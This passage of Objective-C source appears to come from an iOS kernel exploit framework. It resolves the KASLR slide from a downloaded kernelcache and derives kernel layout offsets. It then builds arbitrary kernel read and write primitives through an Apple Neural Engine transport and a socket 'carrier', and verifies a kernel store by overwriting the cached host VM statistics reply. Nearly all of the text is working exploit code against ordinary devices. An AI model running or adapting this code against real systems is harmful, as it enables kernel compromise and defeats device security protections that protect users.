                            ? [NSString stringWithFormat:
                                @"could not download the exact-build kernelcache: %@",
                                downloadError]
                            : @"could not download the exact-build kernelcache";
                        return [self fail:message code:12 error:error];
                    }
                }
                kernelcachePath = cacheURL.path;
                char kcDigest[65] = {0};
                if (kslide_kernelcache_sha256(cacheURL.fileSystemRepresentation,
                                              kcDigest)) {
                    const KRWKernelManifestEntry *group =
                        KRWKernelManifestFindBySHA(machine.UTF8String, kcDigest);
                    [self emit:[NSString stringWithFormat:
                        @"KASLR KERNELCACHE sha256=%s manifest=%s group=%zu",
                        kcDigest, group ? group->identifier : "none",
                        KRWKernelManifestGroupSize(kcDigest)]];
                }
                [self emit:preexistingCache ?
                    @"KASLR using cached exact-build kernelcache" :
                    @"KASLR exact-build kernelcache ready"];
            }

            [self emit:[NSString stringWithFormat:
                @"KASLR disclosure and target derivation starting "
                 "(timeout=%u seconds)", timeoutSeconds]];
            status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
                writableDirectory.fileSystemRepresentation,
                timeoutSeconds, KSLideLogToContext, (__bridge void *)self,
                &result);
            if (status != KSLideStatusKernelcacheUnavailable || bundled ||
                !preexistingCache || attempt != 0) {
                break;
            }
            [self emit:@"KASLR cached kernelcache rejected; downloading a fresh copy"];
            [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
            preexistingCache = NO;
        }

        if (status != KSLideStatusPass) {
            _kaslrRecoveryFailed = (status == KSLideStatusNotFound);
            return [self fail:[NSString stringWithFormat:
                @"KASLR disclosure did not pass: %s",
                kslide_last_reason()] code:12 error:error];
        }
        slide = result.slide;
        base = result.runtimeKernelBase;
        NSString *targetError = nil;
        if (!KRWTargetConfigure(&result.kernelLayout, hwxCPUSubtype,
                                &_target,
                                &targetError)) {
            // Diagnostic dump for unsupported carrier combinations (e.g. A13
            // subtype 3 on redirect planes): storeSlide: is not reached on this
            // path, so surface the derived layout in the shareable run log.
            // Read-only log lines; execution fails at the same clean point.
            const KRWKernelLayout *dl = &result.kernelLayout;
            [self emit:[NSString stringWithFormat:
                @"DERIVED-LAYOUT machine=%@ build=%@ subtype=%u slide=0x%llx base=0x%llx",
                machine, build, hwxCPUSubtype,
                (unsigned long long)slide, (unsigned long long)base]];
            [self emit:[NSString stringWithFormat:
                @"DERIVED-LAYOUT planes read=%u,%u write=%u,%u link=0x%x aneGen=%u",
                dl->readSinkLowPlane, dl->readSinkHighPlane,
                dl->writeLowPlane, dl->writeHighPlane,
                dl->readPostObjectLinkOffset, dl->aneGeneration]];
            [self emit:[NSString stringWithFormat:
                @"DERIVED-LAYOUT bulk ctrl=0x%llx data=0x%llx ack_ctrl=0x%llx ack_data=0x%llx",
                (unsigned long long)dl->bulkReadControlBase,
                (unsigned long long)dl->bulkReadDataBase,
                (unsigned long long)dl->bulkReadAckControlBase,
                (unsigned long long)dl->bulkReadAckDataBase]];
            [self emit:[NSString stringWithFormat:
                @"DERIVED-LAYOUT socket pidhash=0x%llx cnt=0x%llx tbl=0x%llx dbg=0x%llx",
                (unsigned long long)dl->socketPIDHashDescriptor,
                (unsigned long long)dl->socketApertureCountPointer,
                (unsigned long long)dl->socketApertureTablePointer,
                (unsigned long long)dl->socketDebug]];
            [self emit:[NSString stringWithFormat:
                @"DERIVED-LAYOUT scratch=0x%llx trace=0x%llx cnt=0x%llx vmctrl=0x%llx vmdata=0x%llx",
                (unsigned long long)dl->scratchBase,
                (unsigned long long)dl->traceRingBase,
                (unsigned long long)dl->traceRingCounter,
                (unsigned long long)dl->hostVMInfo64ControlBase,
                (unsigned long long)dl->hostVMInfo64DataBase]];
            return [self fail:[NSString stringWithFormat:
                @"kernelcache target derivation failed: %@",
                targetError ?: @"unknown derived target failure"]
                             code:13 error:error];
        }
        if (result.staticKernelBase != _target.staticKernelBase ||
            !ValidSlideFields(&_target, slide, base)) {
            return [self fail:@"KASLR fields disagree with the derived target"
                             code:13 error:error];
        }
        [self storeSlide:slide base:base layout:&result.kernelLayout
                 machine:machine build:build binding:binding];
        self.slide = slide;
        self.runtimeKernelBase = base;
        [self emit:@"KASLR resolved; preparing kernel access"];
    }

    if (_target.hwxCPUSubtype == 0) {
        return [self fail:@"runtime target derivation did not complete"
                         code:13 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"KRW target derived: ANE subtype %u (%@/%@)",
        hwxCPUSubtype, machine, build]];
    if (![self loadTemplates:error]) return NO;

    uint64_t scratch = 0;
    uint64_t staticScratchEnd = 0;
    if (__builtin_add_overflow(_target.scratchBase, slide, &scratch) ||
        __builtin_add_overflow(_target.scratchBase, _target.scratchSize,
                               &staticScratchEnd) ||
        !KRWIsCanonicalKernelAddress(scratch) || _target.scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow" code:14 error:error];
    }
    uint64_t staticTop = _target.staticKernelBase + _target.imageSize;
    if (_target.traceRingBase < _target.staticKernelBase ||
        _target.traceRingBase + 0x18000 > staticTop ||
        _target.scratchBase < _target.staticKernelBase ||
        staticScratchEnd > staticTop) {
        return [self fail:@"derived kernel addresses exceed measured BootKC"
                         code:15 error:error];
    }

    NSError *transportError = nil;
    if (![_transport startForTarget:&_target error:&transportError]) {
        return [self fail:transportError.localizedDescription
                         code:16 error:error];
    }
    [self emit:@"KRW ANE transport ready"];
    self.slide = slide;
    self.runtimeKernelBase = base;
    self.scratchAddress = scratch;
    self.ready = YES;
    // A load can complete without having stored anything, and the two-map zero
    // graph follows pointers that earlier stores put in place. On the iPhone 16
    // family with legacy planes, see one store land first.
    if ([self needsS9StoreProof] &&
        ![self proveS9StoreWithError:error]) {
        self.ready = NO;
        return NO;
    }
    const BOOL isH12 = _target.hwxCPUSubtype == 3;
    const BOOL usesComposedExact = _target.transientZeroWrite;
    if (usesComposedExact && !isH12) {
        // These plans use a validated zero carrier followed by the
        // unsigned-max carrier. They do not need the direct exact-write graph.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
    } else {
        // The socket route needs this 82-field graph before its first read.
        // Publish those ordered writes once before carrier activation.
        [self emit:@"KRW preparing persistent carrier state"];
        if (![self prepareExactWriteScratchWithError:error]) {
            self.ready = NO;
            return NO;
        }
    }
    return YES;
}

#pragma mark - Primitive selection

- (BOOL)activatePrimitiveWithError:(NSError **)error {
    if (_primitives.read && _primitives.write) return YES;
    if (!self.ready) {
        return [self fail:@"primitive activation requires completed initialization"
                         code:99 error:error];
    }

    if (![self supportsStableSocketCarrier]) {
        [self selectRuntimePrimitives];
        [self emit:@"KRW carrier selected: ANE"];
        return YES;
    }

    NSError *carrierError = nil;
    if (![self openStableSocketCarrierWithError:&carrierError]) {
        if (error) *error = carrierError;
        return NO;
    }
    if (![self quiesceTransportWithTimeout:kActivationQuiesceTimeout
                                     error:&carrierError]) {
        NSError *closeError = nil;
        [self closeStableSocketCarrierWithError:&closeError];
        return [self fail:[NSString stringWithFormat:
            @"ANE stop failed: %@; socket cleanup: %@",
            carrierError.localizedDescription ?: @"unknown",
            closeError.localizedDescription ?: @"complete"]
                         code:99 error:error];
    }
    [self markStableSocketCarrierANEStopped];
    if (![self isStableSocketCarrierActive]) {
        return [self fail:@"socket primitive did not become active"
                         code:99 error:error];
    }
    [self selectRuntimePrimitives];
    [self emit:@"KRW carrier selected: socket"];
    return YES;
}

#pragma mark - Selected buffer dispatch

- (BOOL)aneReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t end = 0;
    if (!output || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWIsCanonicalKernelAddress(end)) {
        return [self fail:@"ANE read received an invalid kernel range"
                         code:63 error:error];
    }

    // Compose arbitrary buffers from the fixed HOST_VM_INFO64 copyout relay.
    // Each 8-byte read restores the relay before returning. The caller's
    // target is never modified.
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        if (![self aneRead64AtAddress:wordAddress value:&word error:error]) {
            return NO;
        }
        size_t wordOffset = (size_t)(cursor - wordAddress);
        size_t available = sizeof(word) - wordOffset;
        size_t amount = remaining < available ? remaining : available;
        memcpy(destination, (const uint8_t *)&word + wordOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)aneWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t last = 0;
    if (!input || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"ANE write received an invalid kernel range"
                         code:71 error:error];
    }

    // Snapshot every aligned 8-byte word touched by the request and merge only
    // the caller's bytes. An 8-byte store cannot cross a 16 KiB page boundary.
    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"ANE write shadow is too large" code:73 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    uint64_t *originalWords = original.mutableBytes;
    uint64_t *desiredWords = desired.mutableBytes;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self aneRead64AtAddress:wordAddress
                             value:&originalWords[index]
                             error:error]) {
            return NO;
        }
        desiredWords[index] = originalWords[index];
    }
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] == originalWords[index]) continue;
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        [attempted addIndex:index];
        if (![self write64ExactAtAddress:wordAddress
                                   value:desiredWords[index]
                                   error:&operationError]) {
            operationOK = NO;
            break;
        }
        uint64_t observed = 0;
        if (![self aneRead64AtAddress:wordAddress value:&observed
                             error:&operationError] ||
            observed != desiredWords[index]) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:74 userInfo:@{NSLocalizedDescriptionKey:
                        @"exact 8-byte verification mismatch"}];
            }
            operationOK = NO;
            break;
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            BOOL issued = [self write64ExactAtAddress:wordAddress
                                                value:originalWords[index]
                                                error:&oneError];
            uint64_t observed = 0;
            BOOL verified = issued &&
                [self aneRead64AtAddress:wordAddress value:&observed
                                error:&oneError] &&
                observed == originalWords[index];
            if (!verified) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        return [self fail:[NSString stringWithFormat:
            @"ANE write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:75 error:error];
    }
    return YES;
}

- (BOOL)readAtAddress:(uint64_t)address
               output:(void *)output
                 size:(size_t)size
                error:(NSError **)error {
    if (!_primitives.read) {
        return [self fail:@"kernel read requested before activation"
                         code:99 error:error];
    }
    return _primitives.read(self, address, output, size, error);
}

- (BOOL)writeAtAddress:(uint64_t)address
                 input:(const void *)input
                  size:(size_t)size
                 error:(NSError **)error {
    if (!_primitives.write) {
        return [self fail:@"kernel write requested before activation"
                         code:99 error:error];
    }
    return _primitives.write(self, address, input, size, error);
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout
                              error:(NSError **)error {
    return [_transport drainPendingUnloadsWithTimeout:timeout error:error];
}

- (BOOL)endBulkSessionIfActiveWithError:(NSError **)error {
    // Socket setup and the demo can temporarily redirect the cache. Restore
    // both pointers before ANE stops or any carrier-owned resources close.
    return !_bulk.active || [self endBulkReadSessionWithError:error];
}

- (BOOL)teardownWithError:(NSError **)error {
    if (![self endBulkSessionIfActiveWithError:error]) return NO;
    if (_socket.active &&
        ![self closeStableSocketCarrierWithError:error]) return NO;
    _primitives = (KRWPrimitivePair){0};
    return YES;
}

- (BOOL)needsS9StoreProof {
    return _target.hwxCPUSubtype == 9 &&
        _target.readPostObjectLinkOffset == 0;
}

// Store a known value into the cached HOST_VM_INFO64 reply and read it back
// with host_statistics64. The kernel overwrites that cache about once a second,
// so nothing has to be restored. Only the maximum store is used: the zero store
// is the one that needs its results.
- (BOOL)proveS9StoreWithError:(NSError **)error {
    static const NSUInteger kProofOffset = 0x30;   // faults, never zero
    static const uint64_t kProofValue = 0x00000a5a5a5a5a50ULL;
    static const NSUInteger kProofAttempts = 4;
    uint64_t relay = 0;
    if (__builtin_add_overflow(_target.hostVMInfo64DataBase, self.slide,
                               &relay) ||
        kProofOffset + sizeof(uint64_t) > _target.hostVMInfo64Size) {
        return [self fail:@"S9 store proof address overflow"
                     code:23 error:error];
    }
    uint64_t before = 0, after = 0;
    for (NSUInteger attempt = 1; attempt <= kProofAttempts; ++attempt) {
        kern_return_t kr = KERN_FAILURE;
        mach_msg_type_number_t count = 0;
        // Fills the cache and uses up the rate limit, so the copy below
        // returns the cached bytes until the next refresh.
        NSData *prime = S9HostVMInfo64Copy(16, &kr, &count);
        if (!prime) break;
        before = KRWRead64(prime, kProofOffset);
        if (![self write64MaxAtAddress:relay + kProofOffset value:kProofValue
                                 error:error]) return NO;
        NSData *written = S9HostVMInfo64Copy(1, &kr, &count);
        after = written ? KRWRead64(written, kProofOffset) : 0;
        const BOOL landed = before != kProofValue && after == kProofValue;
        [self emit:[NSString stringWithFormat:
            @"S9_STORE_PROOF attempt=%lu before=%@ after=%@ landed=%d",
            (unsigned long)attempt, KRWHex64(before), KRWHex64(after), landed]];
        if (landed) return YES;
        // A refresh between the store and the copy looks like a miss. Start
        // the next attempt in a fresh cache window.
        usleep(1100 * 1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"S9 store loaded but was not observed: before=%@ after=%@",
        KRWHex64(before), KRWHex64(after)] code:23 error:error];
}

@end
